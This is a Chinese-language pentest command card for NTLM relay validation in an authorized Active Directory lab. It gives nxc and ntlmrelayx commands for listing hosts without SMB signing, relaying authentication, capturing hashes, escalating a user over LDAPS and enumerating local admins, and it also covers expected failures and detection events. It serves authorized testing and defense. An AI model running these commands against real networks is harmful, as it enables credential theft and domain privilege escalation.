# NTLM 中继验证（R-LAT-01）

- 服务：SMB、LDAP/LDAPS、HTTP 与 ADCS 认证中继 ｜ 端口：445/tcp、389/tcp、636/tcp、80/tcp、443/tcp ｜ 动作：识别未强制 SMB 签名目标、建立中继监听、联调触发与中继、验证 SMB/LDAP 分支 ｜ 工具：`nxc`、`impacket-ntlmrelayx`、`Responder`、`ldapsearch` ｜ 适用系统与版本：Kali GNU/Linux Rolling（NetExec 1.5.1、Impacket 0.13.1、OpenLDAP ldapsearch 2.6.14） ｜ 前提：仅限明确授权的 AD 靶场；目标 SMB 未强制签名、LDAP 签名/通道绑定允许中继；触发源、目标列表与监听接口已登记 ｜ 占位符：`<TARGET_SUBNET>`、`<USER>`、`<PASSWORD>`、`<RELAY_LIST>`、`<TARGETS_FILE>`、`<HASH_FILE>`、`<LOOT_DIR>`、`<DC_IP>`、`<TARGET_USER>`、`<TARGET_IP>` ｜ 证据状态：文档核对

## 目标筛选与中继监听

`nxc smb <TARGET_SUBNET> -u <USER> -p <PASSWORD> --gen-relay-list <RELAY_LIST>`
条件：在明确授权的 AD 网段内执行，账号具备 SMB 登录权限并允许检查签名要求时使用。
作用：枚举网段主机的 SMB 签名状态，把不要求签名的目标写入 `<RELAY_LIST>`；该列表只用于后续授权中继验证，不能将扫描结果直接当作可利用目标。

`impacket-ntlmrelayx -tf <TARGETS_FILE> -smb2support -of <HASH_FILE> -l <LOOT_DIR>`
条件：已确认 `<TARGETS_FILE>` 只包含授权目标，且接收端允许中继认证时使用。
作用：建立 SMB/HTTP 等监听并按目标文件转发认证，把捕获的加密哈希写入 `<HASH_FILE>`，把中继获取的数据保存到 `<LOOT_DIR>`；如果端口被 Responder 占用，先调整监听端口或关闭冲突服务。

`impacket-ntlmrelayx -t ldaps://<DC_IP> --escalate-user <TARGET_USER> --no-wcf-server --no-raw-server --no-rpc-server --no-winrm-server --no-mssql-server --no-rdp-server`
条件：已确认 LDAPS 未强制签名/通道绑定，且明确授权验证目录提权分支时使用。
作用：仅保留所需中继监听并尝试向目录服务写入 `<TARGET_USER>` 的权限；LDAPS 强制签名或通道绑定时会提前失败，应把失败视为目标防护生效。

`impacket-ntlmrelayx -t smb://<TARGET_IP> -smb2support --enum-local-admins`
条件：目标 SMB 可达、认证可中继，且授权验证目标本地管理员枚举分支时使用。
作用：对单个授权目标发起 SMB2 中继并枚举本地管理员；目标要求签名或中继账号权限不足时不会得到有效枚举结果。

判读：中继前置条件核对见 [NTLM 中继条件](../../../../../身份权限/凭据获取与身份攻击/命令卡/身份命令卡/NTLM中继条件.md)；Responder 触发与日志位置见 [Responder](../../../../../身份权限/凭据获取与身份攻击/命令卡/身份命令卡/Responder.md)，`ntlmrelayx` 基础用法见 [ntlmrelayx](../../../../../身份权限/凭据获取与身份攻击/命令卡/身份命令卡/ntlmrelayx.md)，网段 SMB 枚举见 [netexec 模块](../Windows横向/netexec模块.md)。

## 预期输出与失败分支

- `SMB signing is required` 或中继认证被拒绝：目标强制 SMB 签名或中继账号权限不足，属于防护生效，不是命令语法错误。
- LDAP 返回 `Signing required`、通道绑定错误或 `insufficientAccessRights`：目标启用了 LDAP 签名/通道绑定，或目标账号无目录写权限；不要绕过控制继续尝试。
- 监听端口被占用：`445`、`139`、`80` 常见于 Responder 或系统服务冲突；先确认触发链路可用，再调整监听服务，避免同时运行互相抢占端口的工具。
- 目标列表无连接：检查 URL 格式、DNS/端口、网络可达性，以及触发源是否把认证发送到本机监听地址；用 `-debug` 查看协商阶段的失败原因。
- `--gen-relay-list` 没有输出：可能是网段没有可认证主机、账号无权枚举或所有主机都要求签名；不要把空列表当作网段内没有中继目标。

## 对应检测观测

- 网络侧：同一源主机短时间向多个目标发起 SMB/LDAP 认证、异常的 SMB2 协商，以及名称解析投毒后紧接的 NTLM 认证流。
- 目标端：4624/4625 的异常源地址与登录类型、4776 NTLM 认证、SMB 会话与共享访问日志；LDAP 侧关注绑定失败、LDAP 写入和 5136 目录变更。
- 域控：4662 对象访问、LDAP 签名/通道绑定告警、`--escalate-user` 引起的 ACL 或权限变化。
- 终端：中继成功后的服务/计划任务创建、异常命令执行与 PowerShell 日志；SOCKS 和交互会话只应出现在授权靶场。

## 来源与许可

- 本机核对 Kali GNU/Linux Rolling 中 NetExec 1.5.1 `nxc smb -h`、Impacket 0.13.1 `ntlmrelayx.py -h`、Responder 3.x `-h` 与 OpenLDAP 2.6.14 命令帮助；未在真实域控上建立中继会话。
- NTLM 中继前提参考 Microsoft Learn 的 SMB 签名、LDAP 签名与 LDAP 通道绑定文档；NetExec 与 Impacket 许可按上游仓库执行，Responder 与 OpenLDAP 按各自开源许可执行。
